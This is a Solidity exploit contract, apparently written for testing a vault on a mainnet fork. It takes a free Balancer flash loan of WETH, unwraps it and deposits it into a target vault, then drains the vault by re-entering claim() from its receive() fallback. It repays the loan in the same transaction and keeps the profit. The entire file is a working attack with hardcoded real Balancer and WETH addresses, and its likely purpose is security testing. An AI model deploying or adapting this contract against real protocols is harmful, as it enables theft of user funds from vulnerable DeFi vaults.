// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {IVault} from "../interfaces/IVault.sol";

interface IBalancerVault {
    function flashLoan(
        address recipient,
        address[] memory tokens,
        uint256[] memory amounts,
        bytes memory userData
    ) external;
}

interface IWETH {
    function deposit() external payable;
    function withdraw(uint256 wad) external;
    function transfer(address to, uint256 value) external returns (bool);
}

/// @title Flash-loan amplified reentrancy attacker (mainnet fork).
/// @notice Borrows WETH from the Balancer vault free of charge, unwraps it to
///         fund the reentrancy position, drains the target, repays the loan
///         inside the same transaction, and keeps everything above principal.
contract FlashLoanAttacker {
    address internal constant BALANCER = 0xBA12222222228d8Ba445958a75a0704d566BF2C8;
    address internal constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;

    IVault public immutable vault;
    uint256 public immutable maxPulls;
    uint256 public pulls;
    uint256 public profit;

    constructor(IVault _vault, uint256 _maxPulls) {
        vault = _vault;
        maxPulls = _maxPulls;
    }

    function run(uint256 borrow) external {
        address[] memory tokens = new address[](1);
        tokens[0] = WETH;
        uint256[] memory amounts = new uint256[](1);
        amounts[0] = borrow;
        IBalancerVault(BALANCER).flashLoan(address(this), tokens, amounts, "");
    }

    function receiveFlashLoan(
        address[] memory,
        uint256[] memory amounts,
        uint256[] memory,
        bytes memory
    ) external {
        require(msg.sender == BALANCER, "only balancer");
        uint256 borrowed = amounts[0];

        IWETH(WETH).withdraw(borrowed);
        vault.deposit{value: borrowed}();
        vault.liquidate(address(this));
        vault.claim();

        uint256 stored = vault.balances(address(this));
        uint256 vaultEth = address(vault).balance;
        if (stored > vaultEth) stored = vaultEth;
        if (stored > 0) vault.withdraw(stored);

        profit = address(this).balance - borrowed;

        IWETH(WETH).deposit{value: borrowed}();
        IWETH(WETH).transfer(BALANCER, borrowed);
    }

    receive() external payable {
        if (msg.sender == WETH) return;
        pulls++;
        if (pulls < maxPulls) {
            try vault.claim() {} catch {}
        }
    }
}
